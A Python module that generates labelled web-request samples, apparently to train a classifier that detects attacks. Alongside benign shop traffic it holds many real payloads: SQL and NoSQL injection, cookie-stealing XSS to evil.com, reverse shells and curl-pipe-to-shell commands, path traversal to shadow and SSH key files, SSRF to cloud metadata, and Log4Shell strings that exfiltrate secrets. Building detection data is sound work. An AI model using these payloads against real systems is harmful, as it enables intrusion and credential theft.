"""
Training data generator for the AI model.

The model needs thousands of examples of "normal" and "attack" requests.
This module builds them by combining real-world attack building blocks
(prefixes, payload cores, comment endings, evasion tricks) with realistic
normal traffic from an online shop, blog and API, including tricky normal
text like "O'Neil", "Tom & Jerry", "select a size from the list".

Classes the AI learns:
  benign, sqli, xss, lfi, cmdi, ssrf, ssti
"""
import random
from urllib.parse import quote

LABELS = ["benign", "sqli", "xss", "lfi", "cmdi", "ssrf", "ssti"]

# ----------------------------------------------------------------- helpers

def rand_case(s, r):
    return "".join(c.upper() if r.random() < 0.5 else c.lower() for c in s)


def space_trick(s, r):
    alt = r.choice(["/**/", "+", "\t", "%20", "%0a", "  ", "/*x*/"])
    return s.replace(" ", alt)


def obfuscate(s, r, strength=0.5):
    if r.random() < strength * 0.6:
        s = rand_case(s, r)
    if r.random() < strength * 0.4:
        s = space_trick(s, r)
    if r.random() < strength * 0.3:
        s = quote(s)
    if r.random() < strength * 0.1:
        s = quote(quote(s))
    return s


PARAMS = ["q", "search", "id", "page", "user", "username", "name", "comment", "text", "msg",
          "file", "path", "url", "redirect", "host", "ip", "cat", "category", "item", "pid",
          "email", "query", "lang", "next", "doc", "template", "view", "sort", "filter", "token"]
PATHS = ["/search", "/products", "/product", "/item", "/login", "/api/v1/users", "/comment",
         "/view", "/download", "/index.php", "/page", "/admin", "/api/search", "/profile",
         "/cart", "/ping", "/fetch", "/preview", "/report", "/blog/post"]


def wrap(payload, r, param=None):
    """Place a payload inside a realistic request string: path?param=payload"""
    path = r.choice(PATHS)
    roll = r.random()
    if roll < 0.12:
        return f"{path}/{payload}"
    if roll < 0.30:
        # attack hidden in a POST body (form or JSON)
        p = param or r.choice(["username", "password", "comment", "email", "name", "q", "message"])
        other = r.choice(["password=x", "password=123456", "submit=1", "rating=5", "email=a@b.com"])
        if r.random() < 0.7:
            return f"{r.choice(['/login', '/register', '/comment', '/contact', '/api/login', path])} {p}={payload}&{other}"
        js = payload.replace('"', '\\"')
        return f'{r.choice(["/api/login", "/api/comments", "/api/search", path])} {{"{p}": "{js}", "x": 1}}'

    p = param or r.choice(PARAMS)
    extra = ""
    if r.random() < 0.3:
        extra = f"&{r.choice(PARAMS)}={r.choice(['1', '2', 'en', 'asc', 'home', '10'])}"
    if r.random() < 0.5:
        return f"{path}?{p}={payload}{extra}"
    return f"{path}?{extra.lstrip('&') + '&' if extra else ''}{p}={payload}"


# ----------------------------------------------------------------- SQL injection
SQL_PREFIX = ["", "1", "1'", "1\"", "'", "\"", "admin'", "x'", "')", "\")", "1)", "1')", "-1", "0'",
              "abc'", "999999'", "1 ", "test'", "%'", "1))"]
SQL_CORE = [
    "or 1=1", "or '1'='1", "or 'a'='a", "or true", "or 1 like 1", "or 2>1", "|| 1=1", "or ''='",
    "and 1=2", "and 1=1", "and '1'='1", "or 1=1 limit 1", "or x=x", "or 0=0", "and 3=3",
    "union select null", "union select null,null,null", "union all select username,password from users",
    "union select 1,2,3", "union select table_name,null from information_schema.tables",
    "union select 1,@@version", "union select 1,load_file('/etc/passwd')", "union select user(),database()",
    "union distinct select 1,group_concat(column_name) from information_schema.columns",
    "and sleep(5)", "or sleep(10)", "and benchmark(5000000,md5(1))", "; waitfor delay '0:0:5'",
    "and pg_sleep(5)", "and if(1=1,sleep(3),0)", "and (select 1 from (select sleep(5))a)",
    "; drop table users", "; delete from orders", "; insert into users values('h','h')",
    "; update users set role='admin'", "; shutdown", "; exec xp_cmdshell('whoami')", "; truncate table logs",
    "order by 1", "order by 10", "group by 1 having 1=1", "having 1=1",
    "and extractvalue(1,concat(0x7e,version()))", "and updatexml(1,concat(0x7e,user()),1)",
    "and 1=(select count(*) from information_schema.tables)", "and exists(select * from users)",
    "and ascii(substr((select database()),1,1))>64", "and substring(@@version,1,1)='5'",
    "and (select count(*) from sysobjects)>0", "or 1=1 into outfile '/var/www/x.php'",
    "and 1=convert(int,(select top 1 name from sysobjects))", "rlike (select (case when (1=1) then 1 else 0x28 end))",
    "and (select substr(password,1,1) from users limit 1)='a'", "or exists(select 1 from dual)",
    "and 1 in (select min(name) from sysobjects)", "; declare @q varchar(99) exec(@q)",
    "or char(65)=char(65)", "and concat(0x3a,user())", "or ascii(1)=49", "and randomblob(500000000)",
    "or json_extract('{}','$')", "and 0x41=0x41", "union select * from sqlite_master",
]
SQL_SUFFIX = ["", "", "--", "-- -", "#", "/*", ";--", "-- x", "'", "%00", " limit 1", "--+"]

NOSQL = [
    "[$ne]=1", "[$gt]=", "[$regex]=.*", "[$where]=sleep(1000)", "[$exists]=true", "[$nin][]=x",
    "{\"$ne\": null}", "{\"$gt\": \"\"}", "{\"$where\": \"this.password.length > 0\"}",
    "' || '1'=='1", "'; return true; var x='", "{\"username\": {\"$regex\": \"^adm\"}}",
    "true, $where: '1 == 1'", "\"; sleep(5000); \"",
]


def gen_sqli(r):
    if r.random() < 0.12:
        n = r.choice(NOSQL)
        if n.startswith("["):
            return f"{r.choice(PATHS)}?{r.choice(['user', 'username', 'password', 'id'])}{n}"
        return wrap(n, r)
    core = r.choice(SQL_CORE)
    pre = r.choice(SQL_PREFIX)
    suf = r.choice(SQL_SUFFIX)
    payload = f"{pre} {core}{' ' if suf and r.random() < 0.5 else ''}{suf}".strip()
    if r.random() < 0.2:
        # keyword splitting with inline comments: UN/**/ION SEL/**/ECT
        for kw in ("union", "select", "from", "sleep"):
            if kw in payload and r.random() < 0.6:
                k = r.randint(1, len(kw) - 1)
                payload = payload.replace(kw, kw[:k] + "/**/" + kw[k:])
    return wrap(obfuscate(payload, r), r)


# ----------------------------------------------------------------- XSS
XSS_FUNCS = ["alert(1)", "alert('xss')", "alert(document.cookie)", "prompt(1)", "confirm(1)",
             "alert`1`", "eval(atob('YWxlcnQoMSk='))", "fetch('//evil.com/'+document.cookie)",
             "document.location='http://evil.com/?c='+document.cookie", "new Image().src='//x.io/?'+document.cookie",
             "eval(String.fromCharCode(97,108,101,114,116,40,49,41))", "top['al'+'ert'](1)",
             "window['alert'](1)", "setTimeout('alert(1)')", "Function('ale'+'rt(1)')()",
             "[].constructor.constructor('alert(1)')()", "location='javascript:alert(1)'",
             "this.src='//evil/'+localStorage.token", "import('//evil.com/x.js')", "print()"]
XSS_TEMPLATES = [
    "<script>{f}</script>", "<script src=//evil.com/x.js></script>", "<ScRiPt>{f}</sCrIpT>",
    "<img src=x onerror={f}>", "<img src=x onerror=\"{f}\">", "<svg onload={f}>", "<svg/onload={f}>",
    "<body onload={f}>", "<iframe src=\"javascript:{f}\"></iframe>", "<iframe srcdoc=\"<script>{f}</script>\">",
    "<a href=\"javascript:{f}\">click</a>", "<details open ontoggle={f}>", "<input autofocus onfocus={f}>",
    "<marquee onstart={f}>", "<video><source onerror={f}></video>", "<audio src=x onerror={f}>",
    "\"><script>{f}</script>", "'><img src=x onerror={f}>", "\" onmouseover=\"{f}", "' onfocus='{f}' autofocus='",
    "</title><script>{f}</script>", "</textarea><svg onload={f}>", "javascript:{f}", "<math><mtext><img src onerror={f}>",
    "<object data=\"javascript:{f}\">", "<embed src=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">",
    "<div style=\"background:url(javascript:{f})\">", "<style>@import'//evil.com/x.css';</style>",
    "<xss onpointerover={f}>xss</xss>", "<body onpageshow={f}>", "${{{f}}}", "<form action=javascript:{f}><input type=submit>",
    "<isindex type=image src=1 onerror={f}>", "<link rel=import href=//evil.com>", "<meta http-equiv=refresh content=0;url=javascript:{f}>",
    "<img src=\"x\" onerror=\"{f}\"/>", "<svg><animate onbegin={f} attributeName=x dur=1s>", "<a href=jAvAsCrIpT:{f}>x</a>",
]


def gen_xss(r):
    t = r.choice(XSS_TEMPLATES).replace("{f}", r.choice(XSS_FUNCS))
    if r.random() < 0.15:
        t = t.replace(" ", r.choice(["/", "\t", "\n", "%0a", "%09"]), 1)
    if r.random() < 0.1:
        t = t.replace("<", "&lt;").replace(">", "&gt;") if r.random() < 0.3 else t.replace("a", "&#97;", 1)
    return wrap(obfuscate(t, r, 0.4), r)


# ----------------------------------------------------------------- Path traversal / LFI / RFI
LFI_TARGETS = ["etc/passwd", "etc/shadow", "etc/hosts", "proc/self/environ", "proc/self/cmdline",
               "windows/win.ini", "windows/system32/drivers/etc/hosts", "boot.ini", "var/log/apache2/access.log",
               "var/www/html/config.php", "home/user/.ssh/id_rsa", "root/.bash_history", "app/.env",
               "web.config", "WEB-INF/web.xml", "etc/issue", "usr/local/app/config.yml", "inetpub/wwwroot/web.config"]
LFI_STEPS = ["../", "..\\", "....//", "..%2f", "%2e%2e/", "%2e%2e%2f", "..%252f", "..;/", ".%2e/", "..%5c", "%c0%ae%c0%ae/"]


def gen_lfi(r):
    roll = r.random()
    if roll < 0.15:
        p = r.choice(["php://filter/convert.base64-encode/resource=index.php", "php://input",
                      "file:///etc/passwd", "expect://id", "zip://upload.zip#shell.php", "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+",
                      "phar://uploads/x.jpg/shell", "php://filter/read=string.rot13/resource=config.php",
                      "file://c:/windows/win.ini"])
    elif roll < 0.25:
        p = r.choice(["http://evil.com/shell.txt?", "https://attacker.io/backdoor.php", "ftp://evil.org/c99.txt",
                      "http://198.51.100.7/r57.php?", "//evil.com/shell.php"])
    elif roll < 0.35:
        p = "/" + r.choice(LFI_TARGETS)
    else:
        step = r.choice(LFI_STEPS)
        p = step * r.randint(1, 8) + r.choice(LFI_TARGETS)
        if r.random() < 0.15:
            p += r.choice(["%00", "%00.jpg", "\x00.png", "?", ".html"])
    return wrap(p, r, r.choice(["file", "path", "page", "doc", "template", "include", "view", "lang", "img", "download"]))


# ----------------------------------------------------------------- Command injection
CMDS = ["cat /etc/passwd", "id", "whoami", "ls -la", "ls /", "uname -a", "pwd", "ps aux", "env",
        "wget http://evil.com/s.sh -O /tmp/s.sh", "curl http://evil.com/x | sh", "curl -d @/etc/passwd evil.com",
        "nc -e /bin/sh 10.0.0.1 4444", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "ping -c 10 127.0.0.1",
        "sleep 10", "echo vulnerable", "rm -rf /tmp/*", "chmod +x /tmp/s.sh", "python -c 'import os;os.system(\"id\")'",
        "perl -e 'print 1'", "net user", "type C:\\boot.ini", "dir c:\\", "ipconfig /all", "systeminfo",
        "powershell -enc SQBFAFgA", "cmd /c whoami", "nslookup evil.com", "cat${IFS}/etc/passwd",
        "/bin/bash -c id", "base64 -d <<< aWQ=", "find / -perm -4000", "head /etc/shadow", "mkfifo /tmp/f",
        "telnet 10.0.0.1 23", "php -r 'system(\"id\");'", "tail -n 5 /var/log/auth.log", "ifconfig"]
CMD_SEP = ["; ", ";", "| ", "|", "|| ", "&& ", "& ", "`{c}`", "$({c})", "\n", "%0a", "; {c} #", "|{c}|"]
CMD_PREFIX = ["", "127.0.0.1", "8.8.8.8", "google.com", "file.txt", "test", "1", "localhost", "a"]


def gen_cmdi(r):
    c = r.choice(CMDS)
    sep = r.choice(CMD_SEP)
    if "{c}" in sep:
        payload = r.choice(CMD_PREFIX) + sep.replace("{c}", c)
    else:
        payload = r.choice(CMD_PREFIX) + sep + c
    if r.random() < 0.1:
        payload = payload.replace(" ", "${IFS}")
    return wrap(obfuscate(payload, r, 0.25), r, r.choice(["host", "ip", "cmd", "exec", "ping", "file", "q", "domain", "addr", "target"]))


# ----------------------------------------------------------------- SSRF
SSRF_HOSTS = ["127.0.0.1", "localhost", "169.254.169.254", "[::1]", "0x7f000001", "2130706433", "0.0.0.0",
              "10.0.0.5", "192.168.1.1", "172.16.0.10", "metadata.google.internal", "127.1", "0177.0.0.1",
              "[0:0:0:0:0:ffff:127.0.0.1]", "localtest.me", "100.100.100.200", "kubernetes.default.svc"]
SSRF_PATHS = ["/", "/admin", "/latest/meta-data/", "/latest/meta-data/iam/security-credentials/",
              "/computeMetadata/v1/", ":22", ":6379", ":3306", ":8080/actuator/env", "/server-status", ":11211",
              "/metadata/instance?api-version=2021-02-01", ":2375/containers/json", ":9200/_cat/indices"]


def gen_ssrf(r):
    if r.random() < 0.2:
        p = r.choice(["gopher://127.0.0.1:6379/_FLUSHALL", "dict://localhost:11211/stat", "ldap://127.0.0.1:389/",
                      "gopher://localhost:25/_HELO", "file:///proc/self/environ", "tftp://10.0.0.1/x",
                      "jar:http://127.0.0.1!/"])
    else:
        p = f"{r.choice(['http', 'https'])}://{r.choice(SSRF_HOSTS)}{r.choice(SSRF_PATHS)}"
    return wrap(obfuscate(p, r, 0.15), r, r.choice(["url", "redirect", "next", "image", "fetch", "callback", "feed", "proxy", "dest", "webhook", "uri", "src"]))


# ----------------------------------------------------------------- SSTI / Log4Shell / XXE
SSTI = ["{{7*7}}", "{{7*'7'}}", "{{config}}", "{{config.items()}}", "{{self.__init__.__globals__}}",
        "{{''.__class__.__mro__[1].__subclasses__()}}", "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
        "{{lipsum.__globals__.os.popen('id').read()}}", "{{cycler.__init__.__globals__.os.popen('ls').read()}}",
        "${7*7}", "${{7*7}}", "#{7*7}", "<%= 7*7 %>", "<%= system('id') %>", "{% import os %}{{os.system('id')}}",
        "${T(java.lang.Runtime).getRuntime().exec('id')}", "{{_self.env.registerUndefinedFilterCallback('exec')}}",
        "${jndi:ldap://evil.com/a}", "${jndi:rmi://10.0.0.1:1099/x}", "${${lower:j}ndi:ldap://x.io/a}",
        "${${::-j}${::-n}${::-d}${::-i}:ldap://e.com/x}", "${jndi:dns://${env:AWS_SECRET_ACCESS_KEY}.evil.com}",
        "*{7*7}", "@(7*7)", "{{range.constructor('return process')()}}", "{php}echo `id`;{/php}",
        "<!DOCTYPE x [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><x>&xxe;</x>",
        "<?xml version=\"1.0\"?><!DOCTYPE d [<!ENTITY % e SYSTEM \"http://evil.com/x.dtd\"> %e;]>",
        "{{4*4}}[[5*5]]", "{{constructor.constructor('alert(1)')()}}", "{{namespace.__init__.__globals__.os.popen('id').read()}}"]


def gen_ssti(r):
    return wrap(obfuscate(r.choice(SSTI), r, 0.15), r, r.choice(["name", "template", "msg", "q", "greeting", "title", "x", "user", "email", "text"]))


# ----------------------------------------------------------------- Benign traffic
WORDS = ("shoes laptop phone charger cable shirt jeans dress watch camera headphones keyboard mouse monitor "
         "book novel coffee tea mug bag backpack wallet perfume lipstick bottle chair desk lamp pillow blanket "
         "football cricket bat ball racket bicycle helmet tent jacket hoodie sneakers sandals socks gloves cap "
         "red blue black white green large small medium cheap best new sale discount offer gift kids women men "
         "wireless bluetooth usb hdmi samsung apple dell hp lenovo nike adidas sony canon logitech").split()
SENTENCES = [
    "great product, fast delivery!", "Is this available in size 10?", "I'd like to update my shipping address",
    "Please select the size from the dropdown", "Where is my order? It's been 5 days", "Love it <3",
    "The price is < 100 and quality is > expected", "Tom & Jerry DVD collection", "AT&T compatible phone",
    "Rock 'n' roll vinyl records", "O'Neil's guide to cooking", "He is 5' 11\" tall", "C# and C++ programming books",
    "50% off on all items #1 best seller", "Can I drop off the package at the store?", "trade union history book",
    "javascript tutorial for beginners", "script writing course", "alert system for elderly people",
    "ping pong table for sale", "cat food 5kg", "shell oil price today", "insert coin to continue - arcade game",
    "How do I delete my account?", "drop shipping business guide", "update: the item arrived broken :(",
    "select your favourite colour", "1-2 business days", "email me at john.doe@example.com", "call me at +92-300-1234567",
    "Order #45213 status", "it's good -- but a bit pricey", "what's the difference between A and B?",
    "Size: M / Color: Black", "Best phone under $500?", "100% cotton t-shirt", "Q&A about returns",
    "Dear team, thanks for the help!", "is 1 = 1 in boolean algebra?", "I'm from Islamabad, do you ship here?",
    "mix flour & sugar, then bake at 180C", "The union of two sets A and B", "From: Ali, To: Sara",
    "where can i find user manual", "the script of the movie was great", "Where's the 'buy now' button?",
    "Version 2.0 (beta) release notes", "x = (a + b) * c", "path/to/file is missing", "admin team is very helpful",
    "please call back @ 5pm", "rating: 4/5 stars", "Hello! How are you?", "new arrivals; summer collection",
    "kids' toys & games", "\"Best seller\" award 2024", "<b>bold</b> text not showing", "sleep mask for travel",
    "file a complaint about delivery", "echo dot smart speaker", "find my order", "type c cable 2m",
]
NAMES = ["Ali", "Sara", "Ahmed", "Fatima", "John", "Maria", "O'Connor", "Zainab", "Usman", "Ayesha", "D'Souza", "Lee"]
CITIES = ["Islamabad", "Lahore", "Karachi", "Peshawar", "London", "New York", "Dubai", "Rawalpindi"]
BENIGN_URLS = ["https://www.google.com/search?q=shoes", "https://example.com/page/2", "https://shop.example.org/cart",
               "/account/orders", "https://www.youtube.com/watch?v=dQw4w9WgXcQ", "/products?category=electronics",
               "https://news.example.com/2024/05/article-title", "https://cdn.example.com/img/logo.png"]


def _benign_value(r):
    roll = r.random()
    if roll < 0.25:
        return " ".join(r.choice(WORDS) for _ in range(r.randint(1, 4)))
    if roll < 0.45:
        return r.choice(SENTENCES)
    if roll < 0.55:
        return str(r.randint(0, 99999))
    if roll < 0.62:
        return r.choice(NAMES) + (" " + r.choice(NAMES) if r.random() < 0.5 else "")
    if roll < 0.67:
        return f"{r.choice(NAMES).lower().replace(chr(39), '')}.{r.randint(1, 99)}@{r.choice(['gmail.com', 'yahoo.com', 'nust.edu.pk', 'outlook.com'])}"
    if roll < 0.72:
        return r.choice(BENIGN_URLS)
    if roll < 0.76:
        return f"{r.randint(2019, 2026)}-{r.randint(1, 12):02d}-{r.randint(1, 28):02d}"
    if roll < 0.80:
        return r.choice(CITIES)
    if roll < 0.84:
        return r.choice(["asc", "desc", "price", "newest", "popular", "en", "ur", "true", "false", "on", "grid", "list"])
    if roll < 0.88:
        return f"{r.choice(['report', 'invoice', 'photo', 'cv', 'notes', 'img'])}_{r.randint(1, 999)}.{r.choice(['pdf', 'jpg', 'png', 'docx', 'txt'])}"
    if roll < 0.92:
        return "".join(r.choice("abcdef0123456789") for _ in range(r.choice([16, 32, 40])))
    if roll < 0.96:
        return f"{{\"productId\": \"{r.randint(1, 9999)}\", \"quantity\": {r.randint(1, 5)}}}"
    return f"{r.choice(WORDS)} {r.choice(['-', '/', '&', '+', ':', '|', ','])} {r.choice(WORDS)}"


BENIGN_PATHS = ["/", "/products", "/product/{n}", "/search", "/cart", "/cart/add", "/checkout", "/login",
                "/register", "/account", "/account/orders/{n}", "/blog", "/blog/{y}/{m}/how-to-choose-{w}",
                "/api/v1/users/{n}", "/api/v1/products", "/api/v2/orders/{n}/items", "/category/{w}",
                "/static/css/main.css", "/static/js/app.{h}.js", "/images/{w}-{n}.jpg", "/about", "/contact",
                "/help/faq", "/reviews/{n}", "/wishlist", "/compare", "/sitemap.xml", "/robots.txt", "/favicon.ico",
                "/download/{w}_{n}.pdf", "/user/{name}/profile", "/docs/getting-started", "/feed.rss"]


PASSWORDS = ["123456", "password", "admin", "qwerty", "letmein", "admin123", "welcome", "iloveyou",
             "P@ssw0rd", "S3cure!Pass#2024", "pakistan123", "ali@1234", "hello-world_99", "Zx9#kL2$", "summer2025!",
             "p@ss--word", "MyDog'sName1", "abc123", "trustno1", "nust#2026"]
USERNAMES = ["admin", "ali.khan", "sara_99", "john", "root", "user1", "test", "ahmed123", "fatima.z",
             "administrator", "guest", "manager", "demo", "zainab", "usman_k"]


def gen_benign_body(r):
    """Normal form / JSON bodies: logins, registrations, comments, orders."""
    kind = r.random()
    if kind < 0.35:
        u, pw = r.choice(USERNAMES), r.choice(PASSWORDS)
        body = f"username={u}&password={pw}" if r.random() < 0.7 else f'{{"username": "{u}", "password": "{pw}"}}'
        path = r.choice(["/login", "/api/login", "/admin/login", "/account/login", "/auth", "/signin"])
    elif kind < 0.55:
        body = (f"name={r.choice(NAMES)}&email={r.choice(NAMES).lower().replace(chr(39), '')}@example.com"
                f"&password={r.choice(PASSWORDS)}&city={r.choice(CITIES)}")
        path = r.choice(["/register", "/signup", "/api/users"])
    elif kind < 0.8:
        body = f"name={r.choice(NAMES)}&comment={r.choice(SENTENCES)}&rating={r.randint(1, 5)}"
        path = r.choice(["/comment", "/reviews", "/contact", "/feedback", "/blog/post/12/comments"])
    else:
        body = (f'{{"items": [{{"id": {r.randint(1, 999)}, "qty": {r.randint(1, 4)}}}], '
                f'"note": "{r.choice(SENTENCES)}", "coupon": "{r.choice(["SAVE10", "WINTER", ""])}"}}')
        path = r.choice(["/api/orders", "/cart/add", "/checkout", "/api/v1/cart"])
    return f"{path} {body}"


def gen_benign(r):
    if r.random() < 0.25:
        return gen_benign_body(r)
    path = r.choice(BENIGN_PATHS).format(
        n=r.randint(1, 99999), y=r.randint(2018, 2026), m=f"{r.randint(1, 12):02d}", w=r.choice(WORDS),
        h="".join(r.choice("abcdef0123456789") for _ in range(8)), name=r.choice(NAMES).lower().replace("'", ""))
    if r.random() < 0.3:
        return path
    n = r.randint(1, 4)
    params = []
    for _ in range(n):
        v = _benign_value(r)
        if r.random() < 0.4:
            v = quote(v)
        params.append(f"{r.choice(PARAMS)}={v}")
    return f"{path}?{'&'.join(params)}"


GENERATORS = {"sqli": gen_sqli, "xss": gen_xss, "lfi": gen_lfi, "cmdi": gen_cmdi, "ssrf": gen_ssrf, "ssti": gen_ssti}


def generate(n_benign=7000, n_per_attack=1400, seed=42):
    r = random.Random(seed)
    data = [(gen_benign(r), "benign") for _ in range(n_benign)]
    for label, gen in GENERATORS.items():
        data += [(gen(r), label) for _ in range(n_per_attack)]
    r.shuffle(data)
    return data
